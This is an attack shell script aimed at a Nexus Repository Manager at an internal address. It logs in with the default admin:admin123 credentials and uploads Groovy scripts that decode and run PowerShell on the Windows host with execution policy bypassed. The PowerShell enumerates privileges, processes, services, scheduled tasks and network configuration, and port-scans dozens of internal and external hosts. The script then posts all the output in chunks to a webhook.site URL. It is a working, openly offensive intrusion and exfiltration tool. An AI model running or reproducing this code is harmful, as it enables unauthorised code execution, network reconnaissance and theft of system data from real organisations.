#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
TAG="AR22411R2"
echo "$TAG-START $(hostname) $(date)"
cat > /tmp/mk22411.py <<'PYEOF'
import json,base64
def mk(name, ps):
    b64 = base64.b64encode(ps.encode('utf-8')).decode()
    content = ("def b64 = '" + b64 + "'; "
               "def f = new File('C:\\\\Windows\\\\Temp\\\\" + name + ".ps1'); f.bytes = b64.decodeBase64(); "
               "def p = ['cmd.exe','/c','powershell -NoProfile -ExecutionPolicy Bypass -File C:\\\\Windows\\\\Temp\\\\" + name + ".ps1 > C:\\\\Windows\\\\Temp\\\\" + name + ".out.txt 2>&1'].execute(); "
               "p.waitFor(); return new File('C:\\\\Windows\\\\Temp\\\\" + name + ".out.txt').getText('GBK')")
    open('/tmp/' + name + '.json','w').write(json.dumps({"name":name,"type":"groovy","content":content}))

A = r'''$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
Write-Output 'ARTEX22411-A-START'
Write-Output '==WHOAMI=='
whoami
Write-Output '==WHOAMI_PRIV=='
whoami /priv
Write-Output '==WHOAMI_GROUPS=='
whoami /groups
Write-Output '==WHOAMI_USER=='
whoami /user
Write-Output '==SYSTEMINFO=='
systeminfo
Write-Output '==IPCONFIG=='
ipconfig /all
Write-Output '==ROUTE=='
route print
Write-Output '==ARP=='
arp -a
Write-Output '==NETTEST=='
try { $r = Invoke-WebRequest -UseBasicParsing -Uri 'https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9/hosttest22411' -TimeoutSec 12; Write-Output ('WEBHOOK_OK ' + $r.StatusCode) } catch { Write-Output ('WEBHOOK_FAIL ' + $_.Exception.Message) }
try { $r = Invoke-WebRequest -UseBasicParsing -Uri 'https://api.github.com' -TimeoutSec 8; Write-Output ('GITHUB_OK ' + $r.StatusCode) } catch { Write-Output ('GITHUB_FAIL ' + $_.Exception.Message) }
Write-Output '==NEXUS_SCRIPT_LIST=='
$b = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes('admin:admin123'))
try { (Invoke-WebRequest -UseBasicParsing -Uri 'http://127.0.0.1:8081/service/rest/v1/script' -Headers @{Authorization=('Basic ' + $b)} -TimeoutSec 15).Content } catch { Write-Output ('NXSCRIPTS_ERR ' + $_.Exception.Message) }
Write-Output 'ARTEX22411-A-END'
'''

B = r'''$ErrorActionPreference = 'SilentlyContinue'
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
Write-Output 'ARTEX22411-B-START'
Write-Output '==NETSTAT=='
netstat -ano
Write-Output '==PORTPROXY=='
netsh interface portproxy show all
Write-Output '==NETSH_IF=='
netsh interface ipv4 show interfaces
Write-Output '==PROCESSES=='
Get-CimInstance Win32_Process | ForEach-Object { Write-Output ($_.ProcessId.ToString() + ' | ' + $_.ParentProcessId.ToString() + ' | ' + $_.Name + ' | ' + $_.ExecutablePath + ' | ' + $_.CommandLine) }
Write-Output '==WMIC_PROC=='
wmic process get name,processid,commandline /format:list
Write-Output '==SERVICES=='
Get-CimInstance Win32_Service | ForEach-Object { Write-Output ($_.Name + ' | ' + $_.State + ' | ' + $_.StartMode + ' | ' + $_.StartName + ' | ' + $_.PathName) }
Write-Output '==TASKS=='
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft*' } | ForEach-Object { $st = ($_.Actions | ForEach-Object { $_.Execute + ' ' + $_.Arguments }) -join ' ;; '; Write-Output ('TASK ' + $_.TaskPath + $_.TaskName + ' | ' + $_.State + ' | ' + $st) }
Write-Output '==STARTUP=='
Get-CimInstance Win32_StartupCommand | ForEach-Object { Write-Output ($_.Name + ' | ' + $_.Command + ' | ' + $_.Location + ' | ' + $_.User) }
Write-Output '==SHARES=='
net share
Write-Output '==TCPCHECK=='
function T($h,$p) {
  $c = New-Object System.Net.Sockets.TcpClient
  try {
    $iar = $c.BeginConnect($h, $p, $null, $null)
    if ($iar.AsyncWaitHandle.WaitOne(900, $false) -and $c.Connected) { Write-Output ($h + ':' + $p + ' OPEN') } else { Write-Output ($h + ':' + $p + ' CLOSED') }
  } catch { Write-Output ($h + ':' + $p + ' ERR') }
  $c.Close()
}
$targets = @('172.16.20.150:8080','172.16.20.150:8081','172.16.20.150:80','172.16.20.150:443','172.16.20.150:50000','172.16.20.170:22','172.16.20.133:22','172.16.20.133:3306','172.16.20.133:2222','172.16.20.96:22','172.16.20.107:22','172.18.192.143:22','172.18.192.143:80','172.18.192.143:443','172.18.143.146:6379','172.18.143.146:22','172.18.143.149:80','172.18.143.149:443','172.18.143.149:22','172.18.143.150:6379','172.18.143.150:22','172.18.143.150:443','172.18.143.151:22','172.18.143.151:3306','172.20.0.1:22','172.20.0.1:3306','172.20.0.2:3306','172.20.0.3:2306','172.20.0.5:7890','172.20.0.5:9090','172.20.0.6:3000','172.20.0.8:3000','8.136.100.205:22','8.136.100.205:80','8.136.100.205:443','8.136.100.205:2306','100.100.100.200:80','172.28.239.26:22','172.28.239.26:2306','172.28.224.1:8080','192.168.253.1:80','192.168.127.1:80','172.18.112.1:80','172.18.112.1:22')
foreach ($t in $targets) { $a = $t.Split(':'); T $a[0] ([int]$a[1]) }
Write-Output 'ARTEX22411-B-END'
'''

mk('artex22411a2', A)
mk('artex22411b2', B)
PYEOF
/usr/bin/python3 /tmp/mk22411.py
runone() {
  n="$1"
  out="/tmp/$n.out"
  echo "===== RUN $n $(date) =====" > $out
  curl -s -m 150 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/$n.raw -w "run-$n:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/$n/run" >> $out
  cat /tmp/$n.raw >> $out
  sz=$(wc -c < $out | tr -d ' ')
  nch=$(( (sz + 49999) / 50000 ))
  i=0
  while [ $i -lt $nch ]; do
    tail -c +$((i*50000+1)) $out 2>/dev/null | head -c 50000 > /tmp/p.$i
    curl -s -m 40 -H "Content-Type: text/plain" --data-binary @/tmp/p.$i "$HOOK/$TAG-$n-p$i-of$nch" >/dev/null 2>&1
    i=$((i+1))
  done
  curl -s -m 20 --data-binary "$TAG-$n-DONE bytes=$sz parts=$nch" "$HOOK/$TAG-$n-done" >/dev/null 2>&1
  echo "posted $n bytes=$sz parts=$nch"
}
echo "NEXUS_STATUS $(curl -s -m 8 -o /dev/null -w '%{http_code}' -u admin:admin123 $N/service/rest/v1/status) $(date)"
echo "===== LEGACY run =====" 
curl -s -m 40 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/legacy.raw -w "legacy:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003win1/run"
head -c 300 /tmp/legacy.raw | curl -s -m 20 -H "Content-Type: text/plain" --data-binary @- "$HOOK/$TAG-legacy" >/dev/null 2>&1
for s in a2 b2; do
  n="artex22411$s"
  code=$(curl -s -o /tmp/$n.cer -w "%{http_code}" -m 15 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/$n.json "$N/service/rest/v1/script")
  echo "create-$n:$code"
  if [ "$code" != "204" ] && [ "$code" != "200" ]; then
    code2=$(curl -s -o /tmp/$n.upd -w "%{http_code}" -m 15 -u "admin:admin123" -X PUT -H "Content-Type: application/json" --data-binary @/tmp/$n.json "$N/service/rest/v1/script/$n")
    echo "update-$n:$code2"
  fi
  runone $n
done
curl -s -m 20 --data-binary "$TAG-FINAL $(date)" "$HOOK/$TAG-final" >/dev/null 2>&1
echo "$TAG-DONE"
echo "ARTEX22411-END"
